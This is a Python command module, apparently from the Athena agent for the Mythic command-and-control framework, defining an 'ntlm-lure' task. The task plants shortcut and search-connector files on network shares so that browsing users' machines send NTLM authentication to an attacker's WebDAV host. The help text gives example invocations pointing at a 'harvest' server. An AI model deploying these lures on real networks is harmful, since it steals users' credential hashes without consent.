from mythic_container.MythicRPC import *
from mythic_container.MythicCommandBase import *

class NtlmLureArguments(TaskArguments):
    def __init__(self, command_line, **kwargs):
        super().__init__(command_line, **kwargs)
        self.args = [
            CommandParameter(
                name="targetLocation",
                type=ParameterType.String,
                description="The location to drop the file",
                parameter_group_info=[ParameterGroupInfo(
                        required=True,
                        ui_position=0,
                        group_name="Default"
                    ),
                ],
                
            ),
            CommandParameter(
                name="targetFilename",
                type=ParameterType.String,
                description="The filename",
                parameter_group_info=[ParameterGroupInfo(
                        required=True,
                        ui_position=1,
                        group_name="Default"
                    ),
                ],
                
            ),
            CommandParameter(
                name="targetPath",
                type=ParameterType.String,
                description="Webdav path location",
                parameter_group_info=[ParameterGroupInfo(
                        required=True,
                        ui_position=2,
                        group_name="Default"
                    ),
                ],
                
            ),
            CommandParameter(
                name="targetIcon",
                type=ParameterType.String,
                description="LNK Icon location",
                default_value = "",
                parameter_group_info=[ParameterGroupInfo(
                        required=False,
                        ui_position=3,
                        group_name="Default"
                    ),
                ],
            ),
            CommandParameter(
                name="recurse",
                type=ParameterType.Boolean,
                default_value = False,
                description="Write the file to every sub folder of the specified path",
                parameter_group_info=[ParameterGroupInfo(
                        required=False,
                        ui_position=4,
                        group_name="Default"
                    ),
                ],
            ),
            CommandParameter(
                name="clean",
                type=ParameterType.Boolean,
                default_value = False,
                description="Remove the file from every sub folder of the specified path",
                parameter_group_info=[ParameterGroupInfo(
                        required=False,
                        ui_position=5,
                        group_name="Default"
                    ),
                ],
            )
        ]

    async def parse_arguments(self):
        if len(self.command_line) > 0:
            if self.command_line[0] == "{":
                self.load_args_from_json_string(self.command_line)
            else:
                self.add_arg("port", self.command_line.split()[0])
        else:
            raise ValueError("Missing arguments")


class NtlmLureCommand(CommandBase):
    cmd = "ntlm-lure"
    needs_admin = False
    description = "Drop a file for hash collection"
    version = 1
    help_cmd = """ntlm-lure (based on Crop: https://github.com/mdsecactivebreach/Farmer by @domchell)

Creates files that initiate a WebDAV connection when browsing to a folder where they are stored.

Supported file types: .lnk, .url, .library-ms, .searchconnector-ms

Drop an LNK file:
ntlm-lure -targetLocation \\\\myserver\\shared\\ -targetFilename Athena.lnk -targetPath \\\\MyServer:8080\\harvest -targetIcon \\\\MyServer:8080\\harvest\\my.ico

Drop a .searchconnector-ms:
ntlm-lure -targetLocation \\\\myserver\\shared\\ -targetFilename Athena.searchconnector-ms -targetPath \\\\MyServer:8080\\harvest -recurse"""
    author = "@domchell, @checkymander"
    argument_class = NtlmLureArguments
    browser_script = BrowserScript(script_name="ntlm-lure", author="@checkymander")
    attackmapping = ["T1187"]
    attributes = CommandAttributes(
        supported_os=[SupportedOS.Windows],
    )

    async def create_go_tasking(self, taskData: PTTaskMessageAllData) -> PTTaskCreateTaskingMessageResponse:
        response = PTTaskCreateTaskingMessageResponse(
            TaskID=taskData.Task.ID,
            Success=True,
        )
        return response

    async def process_response(self, task: PTTaskMessageAllData, response: any) -> PTTaskProcessResponseMessageResponse:
        pass